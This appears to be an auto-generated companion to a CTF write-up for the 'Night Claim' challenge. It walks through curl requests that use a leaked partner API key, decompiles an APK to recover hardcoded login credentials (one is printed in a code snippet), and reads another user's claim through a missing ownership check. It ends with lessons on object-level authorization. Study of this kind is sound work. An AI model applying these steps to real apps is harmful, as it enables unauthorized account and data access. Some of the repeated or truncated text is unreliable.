# Night Claim

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-11D32795FDE64E4F`
> Repository: patorsiang/ctf-writeups
> Original path: events/2026/secplayground-hackloween/night-claim/README.md
> Source: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/events/2026/secplayground-hackloween/night-claim/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** SECPlayground Hackloween CTF 2026 (live competition)
**Difficulty:** 

## Description

“Alice's phone shows stop A-101 on van 4, but the night claim is on the depot desk. Find the claim and read its seal.” The target hosted SPGDrop, a driver-phone web app for Alice. Its route API exposed the claim reference. The desk then required Alice's session, which came from credentials embedded in the challenge APK.

## Concept

“Alice's phone shows stop A-101 on van 4, but the night claim is on the depot desk. Find the claim and read its seal.” The target hosted SPGDrop, a driver-phone web app for Alice. Its route API exposed the claim reference. The desk then required Alice's session, which came from credentials embedded in the challenge APK.

## Objective

Reproduce the documented solution for Night Claim and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Inspect the driver app and package files
- 1. Inspect the driver app and package files (command 2)
- 2. Follow the partner API to the claim reference
- 2. Follow the partner API to the claim reference (command 2)

## Tools

curl, strings, file, jadx

## Phases

### analysis: 1. Inspect the driver app and package files

The home page identified SPGDrop, Alice, van 4, and stop A-101. It linked to the APK and a package page. The served properties file named the route endpoint and partner key:

```bash
BASE='http://{target_ip}'
curl -i "$BASE/"
curl -i "$BASE/package/"
curl -i "$BASE/package/assets/client.properties"
```

### analysis: 1. Inspect the driver app and package files (command 2)

The home page identified SPGDrop, Alice, van 4, and stop A-101. It linked to the APK and a package page. The served properties file named the route endpoint and partner key:

Documented artifact:
lane.api=/api/v1/routes/mine
lane.partner.key=yard-partner-4c2

### analysis: 2. Follow the partner API to the claim reference

A request without a partner header returned: After trying plausible header names, X-Partner-Key worked. The route list returned Alice's route and the numeric route ID. Fetching that route exposed the claim ID and desk path: The first response was: The route lookup returned: The route endpoint returned the claim reference, but the desk did not yet allow access. A request without Alice's session returned 401 with The desk wants Alice's session.

```bash
BASE='http://{target_ip}'
curl -i "$BASE/api/v1/routes/mine"
```

**Expected:** {"error":"A partner key is required."}
...
{"driver":"alice","note":"Leave at the side door.","route":"/api/v1/routes/4","stop":"A-101","van":"4"}
...
{"claim":"N-4401","desk":"/desk/claims/N-4401","van":"4"}

### analysis: 2. Follow the partner API to the claim reference (command 2)

A request without a partner header returned: After trying plausible header names, X-Partner-Key worked. The route list returned Alice's route and the numeric route ID. Fetching that route exposed the claim ID and desk path: The first response was: The route lookup returned: The route endpoint returned the claim reference, but the desk did not yet allow access. A request without Alice's session returned 401 with The desk wants Alice's session.

```bash
BASE='http://{target_ip}'
curl -i -H 'X-Partner-Key: yard-partner-4c2' \
  "$BASE/api/v1/routes/mine"
curl -i -H 'X-Partner-Key: yard-partner-4c2' \
  "$BASE/api/v1/routes/4"
```

**Expected:** {"error":"A partner key is required."}
...
{"driver":"alice","note":"Leave at the side door.","route":"/api/v1/routes/4","stop":"A-101","van":"4"}
...
{"claim":"N-4401","desk":"/desk/claims/N-4401","van":"4"}

### analysis: 3. Reject the visible training credentials

/desk/claims/night displayed a login form pre-filled with alice and lane-alice, labeled “Training handset.” Posting those visible values failed with 401 and That sign-in was not accepted. They were decoys:

```bash
BASE='http://{target_ip}'
curl -i "$BASE/desk/claims/N-4401"
curl -i "$BASE/desk/claims/night"
curl -i --data-urlencode 'user=alice' \
  --data-urlencode 'password=<REDACTED_SECRET>' \
  "$BASE/login"
```

### analysis: 4. Decompile the APK for the c01 credentials

The APK was available at /downloads/spgdrop-c01.apk. It was 25,119 bytes, with SHA-256 86e0b920aba5dcac782d0b5cddaec49334c75fc31ffff0b5b3951dea862d96d0. APK files are ZIP archives. On macOS, install JADX with brew install jadx if needed. Unzip and decompile the APK: BuildConfig.java identified this build as CODE = "c01", titled “The missing lantern.” MainActivity.java calls addRequestDesk only when the build code is c03 or c04. The generic copy about APK and handset-backup evidence sits inside t

```bash
BASE='http://{target_ip}'
curl -fsS "$BASE/downloads/spgdrop-c01.apk" -o /tmp/spgdrop-c01.apk
shasum -a 256 /tmp/spgdrop-c01.apk
unzip -q /tmp/spgdrop-c01.apk -d /tmp/spgdrop-c01-extracted
jadx -d /tmp/spgdrop-c01-jadx /tmp/spgdrop-c01.apk
```

### analysis: 4. Decompile the APK for the c01 credentials (command 2)

The APK was available at /downloads/spgdrop-c01.apk. It was 25,119 bytes, with SHA-256 86e0b920aba5dcac782d0b5cddaec49334c75fc31ffff0b5b3951dea862d96d0. APK files are ZIP archives. On macOS, install JADX with brew install jadx if needed. Unzip and decompile the APK: BuildConfig.java identified this build as CODE = "c01", titled “The missing lantern.” MainActivity.java calls addRequestDesk only when the build code is c03 or c04. The generic copy about APK and handset-backup evidence sits inside t

```java
public static final String DESK_PASSWORD = "lantern-veil-31";
public static final String DESK_USER = "alice";
```

### analysis: 5. Log in and read the seal

The embedded credentials produced a 302 response and an HTTP-only session cookie. Store that cookie outside the challenge folder, then request the claim page: The page title was Claim N-4401. Its body included: The seal contained the confirmed flag.

```bash
BASE='http://{target_ip}'
curl -i -c /tmp/night-claim.cookies \
  --data-urlencode 'user=alice' \
  --data-urlencode 'password=<REDACTED_SECRET>' \
  "$BASE/login"
curl -i -b /tmp/night-claim.cookies \
  "$BASE/desk/claims/N-4401"
```

**Expected:** Night claim for van 4. Alice's session opened it. The desk did not check that this claim was hers.
<REDACTED_FLAG>

## Lessons Learned

- Check authorization for each object, not only whether a request has a valid API key or session. Both the route-to-claim lookup and the desk page lacked an ownership check.
- Treat secrets embedded in mobile apps as recoverable. JADX made the Java constants readable without running the app.
- Verify that a code path executes for the target build variant before following its strings. Shared APKs can contain clues for other challenges.

## Source

- Repository: `patorsiang/ctf-writeups`
- Path: `events/2026/secplayground-hackloween/night-claim/README.md`
- Commit: `035b7b41773f74bca12eb1cda7b3facfa567966b`
- URL: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/events/2026/secplayground-hackloween/night-claim/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
